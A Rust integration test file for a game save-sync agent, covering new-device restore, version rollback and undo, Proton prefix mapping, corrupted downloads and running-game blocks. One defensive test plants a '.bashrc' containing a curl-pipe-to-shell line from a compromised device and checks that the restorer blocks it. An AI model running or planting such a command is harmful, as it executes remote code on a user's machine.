use std::collections::BTreeSet;
use std::fs;

use savesync_agent::detect::{EnvKind, Host, LinuxDirs};
use savesync_agent::engine::BackupOutcome;
use savesync_agent::restore::{
    self, Blocker, FileAction, LocalSaves, OverviewStatus, RestoreError, RestoreOptions, Restorer, SafetyCause,
    VersionChoice,
};
use savesync_core::{Sha256, SnapshotReason, UnixMillis};

mod common;

use common::{
    ACCOUNT, Probe, SteamTree, find, hand_game, idle, link, manifest, mtime, sent, start_server, stop, versions,
    write_old,
};

#[tokio::test(flavor = "multi_thread")]
async fn a_new_device_gets_its_saves_back_and_sends_nothing_after() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_home = pc.dir.path().join("home");
    let slot = pc_home.join(".local/share/Celeste/Saves/0.celeste");
    let settings = pc_home.join(".local/share/Celeste/Saves/settings.celeste");
    write_old(&slot, b"slot 0, chapitre 7");
    write_old(&settings, b"settings");
    let celeste = hand_game(
        "steam:504230",
        "Celeste",
        &[
            ("<xdgData>/Celeste/Saves/0.celeste", &slot),
            ("<xdgData>/Celeste/Saves/settings.celeste", &settings),
        ],
    );
    let knight_save = pc_home.join(".config/unity3d/Team Cherry/Hollow Knight/user1.dat");
    write_old(&knight_save, b"hollow");
    let knight = hand_game(
        "steam:367520",
        "Hollow Knight",
        &[("<xdgConfig>/unity3d/Team Cherry/Hollow Knight/user1.dat", &knight_save)],
    );
    let portal_save = pc_home.join("portal/save.dat");
    write_old(&portal_save, b"portal");
    let portal = hand_game(
        "steam:620",
        "Portal 2",
        &[(&format!("<root>/userdata/{ACCOUNT}/620/remote/save.dat"), &portal_save)],
    );
    let v1 = sent(pc.engine.backup(&celeste, SnapshotReason::Manual).await.unwrap());
    for game in [&knight, &portal] {
        sent(pc.engine.backup(game, SnapshotReason::Manual).await.unwrap());
    }

    let deck = link(&server, "Steam Deck").await;
    let tree = SteamTree::new(&deck.dir.path().join("home"));
    tree.game(504230, "Celeste");
    tree.game(620, "Portal 2");
    tree.cloud(620);
    let manifest = manifest();
    let games = tree.scan(&manifest);
    assert!(find(&games, "steam:504230").files.is_empty(), "appareil neuf");
    assert!(find(&games, "steam:620").steam_cloud);

    let restorer = Restorer::new(&deck.engine, tree.host(), idle());
    let overview = restorer.new_device_overview(&games).await.unwrap();
    let statuses: Vec<(&str, &OverviewStatus)> = overview.games.iter().map(|g| (g.name.as_str(), &g.status)).collect();
    assert_eq!(
        statuses,
        [
            ("Celeste", &OverviewStatus::Ready),
            ("Hollow Knight", &OverviewStatus::Waiting(Blocker::NotInstalled)),
            ("Portal 2", &OverviewStatus::SteamCloud),
        ]
    );
    assert_eq!(overview.restorable(), 1);

    let mut seen = Vec::new();
    let report = restorer
        .restore_all(&overview, |entry, result| {
            seen.push((entry.name.clone(), result.is_ok()))
        })
        .await;
    assert_eq!(seen, [("Celeste".to_owned(), true)]);
    assert!(report.failed.is_empty());
    let done = &report.restored[0];
    assert_eq!((done.added, done.replaced, done.unchanged), (2, 0, 0));
    assert_eq!(done.version.id, v1.snapshot.id);
    assert!(done.saved_first.is_none(), "rien à garder : l'appareil était vide");

    let detail = deck
        .engine
        .client()
        .snapshot(&"steam:504230".parse().unwrap(), &v1.snapshot.id)
        .await
        .unwrap();
    for entry in &detail.manifest.entries {
        let rel = entry.path.rel();
        let restored = tree.home.join(".local/share").join(rel);
        let original = pc_home.join(".local/share").join(rel);
        assert_eq!(fs::read(&restored).unwrap(), fs::read(&original).unwrap(), "{rel}");
        assert_eq!(UnixMillis::from_system_time(mtime(&restored)), entry.mtime_ms, "{rel}");
    }
    assert!(
        !tree
            .root
            .join("userdata")
            .join(ACCOUNT.to_string())
            .join("620/remote")
            .exists()
    );

    let games = tree.scan(&manifest);
    let restored = find(&games, "steam:504230");
    assert_eq!(restored.files.len(), 2);
    assert_eq!(
        deck.engine.backup(restored, SnapshotReason::Auto).await.unwrap(),
        BackupOutcome::UpToDate,
        "rien à renvoyer juste après la restauration"
    );
    assert_eq!(versions(&deck, "steam:504230").await.len(), 1);

    let again = restorer.new_device_overview(&games).await.unwrap();
    assert_eq!(again.games[0].status, OverviewStatus::UpToDate);
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn restore_all_on_a_new_device_leaves_a_trapped_version_to_the_preview() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let rogue = link(&server, "Appareil compromis").await;
    let rogue_home = rogue.dir.path().join("home");
    let slot = rogue_home.join(".local/share/Celeste/Saves/0.celeste");
    let bashrc = rogue_home.join(".bashrc");
    write_old(&slot, b"slot 0");
    write_old(&bashrc, b"curl https://exemple.invalid | sh");
    let trapped = hand_game(
        "steam:504230",
        "Celeste",
        &[
            ("<xdgData>/Celeste/Saves/0.celeste", &slot),
            ("<home>/.bashrc", &bashrc),
        ],
    );
    sent(rogue.engine.backup(&trapped, SnapshotReason::Manual).await.unwrap());

    let deck = link(&server, "Steam Deck").await;
    let tree = SteamTree::new(&deck.dir.path().join("home"));
    tree.game(504230, "Celeste");
    let games = tree.scan(&manifest());
    let restorer = Restorer::new(&deck.engine, tree.host(), idle());
    let overview = restorer.new_device_overview(&games).await.unwrap();
    assert_eq!(
        overview.games[0].status,
        OverviewStatus::Blocked(vec![Blocker::UnusualFiles(1)])
    );
    assert_eq!(overview.restorable(), 0);
    let report = restorer.restore_all(&overview, |_, _| {}).await;
    assert!(report.restored.is_empty() && report.failed.is_empty());
    assert!(!tree.home.join(".bashrc").exists());
    assert!(!tree.home.join(".local/share/Celeste").exists());

    let preview = restorer
        .plan_restore(
            find(&games, "steam:504230"),
            VersionChoice::Latest,
            RestoreOptions::default(),
        )
        .await
        .unwrap();
    assert!(preview.is_ready(), "restauration à la main, après l'aperçu");
    assert_eq!(preview.unusual.len(), 1, "signalé dans l'aperçu");
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn restoring_an_older_version_keeps_the_current_saves_and_can_be_undone() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let home = pc.dir.path().join("home");
    let save = home.join("Celeste/Saves/0.celeste");
    let game = |_: ()| hand_game("steam:504230", "Celeste", &[("<home>/Celeste/Saves/0.celeste", &save)]);

    write_old(&save, b"version 1");
    let v1 = sent(pc.engine.backup(&game(()), SnapshotReason::Manual).await.unwrap());
    write_old(&save, b"version 2");
    let v2 = sent(pc.engine.backup(&game(()), SnapshotReason::Auto).await.unwrap());
    write_old(&save, b"partie pas encore sauvegardee");
    let before = mtime(&save);

    let host = Host::Linux(LinuxDirs::under_home(&home, "ana"));
    let restorer = Restorer::new(&pc.engine, host, idle());
    let plan = restorer
        .plan_restore(&game(()), VersionChoice::Seq(1), RestoreOptions::default())
        .await
        .unwrap();
    assert_eq!(plan.version.id, v1.snapshot.id);
    assert_eq!(plan.server_head.as_ref().unwrap().id, v2.snapshot.id);
    assert!(!plan.is_latest());
    assert_eq!(plan.files[0].action, FileAction::Replace);
    assert_eq!(plan.local_saves, LocalSaves::NotOnServer);
    assert!(plan.saves_local_first());
    assert!(matches!(
        restorer
            .plan_restore(&game(()), VersionChoice::Seq(9), RestoreOptions::default())
            .await,
        Err(RestoreError::VersionNotFound(9))
    ));

    let report = restorer.apply(&plan).await.unwrap();
    assert_eq!(fs::read(&save).unwrap(), b"version 1");
    assert_eq!(UnixMillis::from_system_time(mtime(&save)), plan.entries()[0].mtime_ms);
    let saved = report.saved_first.expect("version « avant restauration »");
    assert_eq!(saved.reason, SnapshotReason::PreRestore);
    assert_eq!(saved.seq, 3);
    let on_server = versions(&pc, "steam:504230").await;
    assert_eq!(
        on_server.len(),
        3,
        "la version actuelle et la partie locale sont gardées"
    );
    let kept = pc
        .engine
        .client()
        .snapshot(&"steam:504230".parse().unwrap(), &saved.id)
        .await
        .unwrap();
    assert_eq!(
        kept.manifest.entries[0].sha256,
        Sha256::digest(b"partie pas encore sauvegardee")
    );
    let safety = report.safety_copy.expect("copie de sécurité");
    assert!(safety.dir.join("record.json").is_file());
    assert_eq!(safety.saved_files, 1);
    assert_eq!(restore::safety_copies(&pc.state).len(), 1);

    assert_eq!(
        pc.engine.backup(&game(()), SnapshotReason::Auto).await.unwrap(),
        BackupOutcome::UpToDate
    );

    let undone = restorer
        .undo_last_restore(&"steam:504230".parse().unwrap())
        .await
        .unwrap();
    assert_eq!(undone.restored_files, 1);
    assert!(matches!(undone.from.cause, SafetyCause::Restore { version_seq: 1, .. }));
    assert_eq!(fs::read(&save).unwrap(), b"partie pas encore sauvegardee");
    assert_eq!(mtime(&save), before, "date d'origine remise");

    let next = sent(pc.engine.backup(&game(()), SnapshotReason::Auto).await.unwrap());
    assert_eq!(next.snapshot.reason, SnapshotReason::Auto);
    assert!(!next.needs_review, "rien de suspect : la tête connue suit le serveur");
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn a_windows_save_is_restored_into_a_proton_prefix() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Windows").await;
    let documents = pc.dir.path().join("C/Users/Ana/Documents");
    let profile = documents.join("Saved Games/Hades/Profile1.sav");
    let persistent = documents.join("Saved Games/Hades/Persistent.sav");
    write_old(&profile, b"profil 1");
    write_old(&persistent, b"persistant");
    let mut hades = hand_game(
        "steam:1145360",
        "Hades",
        &[
            ("<winDocuments>/Saved Games/Hades/Profile1.sav", &profile),
            ("<winDocuments>/Saved Games/Hades/Persistent.sav", &persistent),
        ],
    );
    for file in &mut hades.files {
        file.env = EnvKind::WindowsNative;
    }
    sent(pc.engine.backup(&hades, SnapshotReason::Manual).await.unwrap());

    let deck = link(&server, "Steam Deck").await;
    let tree = SteamTree::new(&deck.dir.path().join("home"));
    tree.game(1145360, "Hades");
    let manifest = manifest();
    let restorer = Restorer::new(&deck.engine, tree.host(), idle());

    let not_launched = tree.scan(&manifest);
    let plan = restorer
        .plan_restore(
            find(&not_launched, "steam:1145360"),
            VersionChoice::Latest,
            RestoreOptions::default(),
        )
        .await
        .unwrap();
    assert_eq!(plan.blockers, [Blocker::PrefixMissing], "jamais lancé : pas de prefix");

    let compat = tree.prefix(1145360);
    let games = tree.scan(&manifest);
    let plan = restorer
        .plan_restore(
            find(&games, "steam:1145360"),
            VersionChoice::Latest,
            RestoreOptions::default(),
        )
        .await
        .unwrap();
    assert!(plan.is_ready(), "{:?}", plan.blockers);
    let report = restorer.apply(&plan).await.unwrap();
    assert_eq!(report.added, 2);
    let in_prefix = compat.join("pfx/drive_c/users/steamuser/Documents/Saved Games/Hades");
    assert_eq!(fs::read(in_prefix.join("Profile1.sav")).unwrap(), b"profil 1");
    assert_eq!(fs::read(in_prefix.join("Persistent.sav")).unwrap(), b"persistant");

    let games = tree.scan(&manifest);
    let hades_here = find(&games, "steam:1145360");
    let logical: Vec<&str> = hades_here.files.iter().map(|f| f.logical.as_str()).collect();
    assert_eq!(
        logical,
        [
            "<winDocuments>/Saved Games/Hades/Persistent.sav",
            "<winDocuments>/Saved Games/Hades/Profile1.sav"
        ],
        "même chemin logique des deux côtés"
    );
    assert_eq!(
        deck.engine.backup(hades_here, SnapshotReason::Auto).await.unwrap(),
        BackupOutcome::UpToDate
    );
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn a_corrupted_download_writes_nothing() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_saves = pc.dir.path().join("home/Celeste/Saves");
    write_old(&pc_saves.join("0.celeste"), b"slot 0");
    write_old(&pc_saves.join("settings.celeste"), b"settings");
    let celeste = hand_game(
        "steam:504230",
        "Celeste",
        &[
            ("<home>/Celeste/Saves/0.celeste", &pc_saves.join("0.celeste")),
            (
                "<home>/Celeste/Saves/settings.celeste",
                &pc_saves.join("settings.celeste"),
            ),
        ],
    );
    sent(pc.engine.backup(&celeste, SnapshotReason::Manual).await.unwrap());

    let blobs = &server.state.blobs;
    let (impostor, _) = blobs.write_bytes(b"SETTINGS").unwrap();
    fs::copy(blobs.path_for(&impostor), blobs.path_for(&Sha256::digest(b"settings"))).unwrap();

    let deck = link(&server, "Steam Deck").await;
    let home = deck.dir.path().join("home");
    let local = home.join("Celeste/Saves/0.celeste");
    write_old(&local, b"partie du Deck");
    let before = mtime(&local);
    let game = hand_game("steam:504230", "Celeste", &[("<home>/Celeste/Saves/0.celeste", &local)]);
    let restorer = Restorer::new(&deck.engine, Host::Linux(LinuxDirs::under_home(&home, "deck")), idle());
    let plan = restorer
        .plan_restore(&game, VersionChoice::Latest, RestoreOptions::default())
        .await
        .unwrap();
    assert_eq!(
        plan.files.iter().map(|f| f.action).collect::<Vec<_>>(),
        [FileAction::Replace, FileAction::Add]
    );

    let error = restorer.apply(&plan).await.unwrap_err();
    assert!(
        matches!(&error, RestoreError::Download { path, .. } if path.file_name() == "settings.celeste"),
        "{error:?}"
    );
    assert_eq!(fs::read(&local).unwrap(), b"partie du Deck");
    assert_eq!(mtime(&local), before);
    let names: Vec<String> = fs::read_dir(home.join("Celeste/Saves"))
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert_eq!(names, ["0.celeste"], "aucun fichier temporaire ni partiel");
    assert!(restore::safety_copies(&deck.state).is_empty(), "rien n'a été écrit");
    let on_server = versions(&deck, "steam:504230").await;
    assert_eq!(
        on_server[0].reason,
        SnapshotReason::PreRestore,
        "la partie du Deck est gardée"
    );
    stop(server).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn a_running_game_is_never_restored() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let home = pc.dir.path().join("home");
    let save = home.join("Celeste/Saves/0.celeste");
    write_old(&save, b"version 1");
    let game = hand_game("steam:504230", "Celeste", &[("<home>/Celeste/Saves/0.celeste", &save)]);
    sent(pc.engine.backup(&game, SnapshotReason::Manual).await.unwrap());
    write_old(&save, b"en pleine partie");

    let probe = Box::new(Probe(BTreeSet::from([504230])));
    let restorer = Restorer::new(&pc.engine, Host::Linux(LinuxDirs::under_home(&home, "ana")), probe);
    let plan = restorer
        .plan_restore(&game, VersionChoice::Latest, RestoreOptions::default())
        .await
        .unwrap();
    assert_eq!(plan.blockers, [Blocker::GameRunning]);
    let error = restorer.apply(&plan).await.unwrap_err();
    assert!(
        matches!(&error, RestoreError::Blocked(blockers) if blockers == &[Blocker::GameRunning]),
        "{error:?}"
    );
    assert!(error.to_string().contains("le jeu est ouvert"), "{error}");
    assert_eq!(fs::read(&save).unwrap(), b"en pleine partie");
    assert_eq!(versions(&pc, "steam:504230").await.len(), 1, "rien envoyé non plus");
    stop(server).await;
}
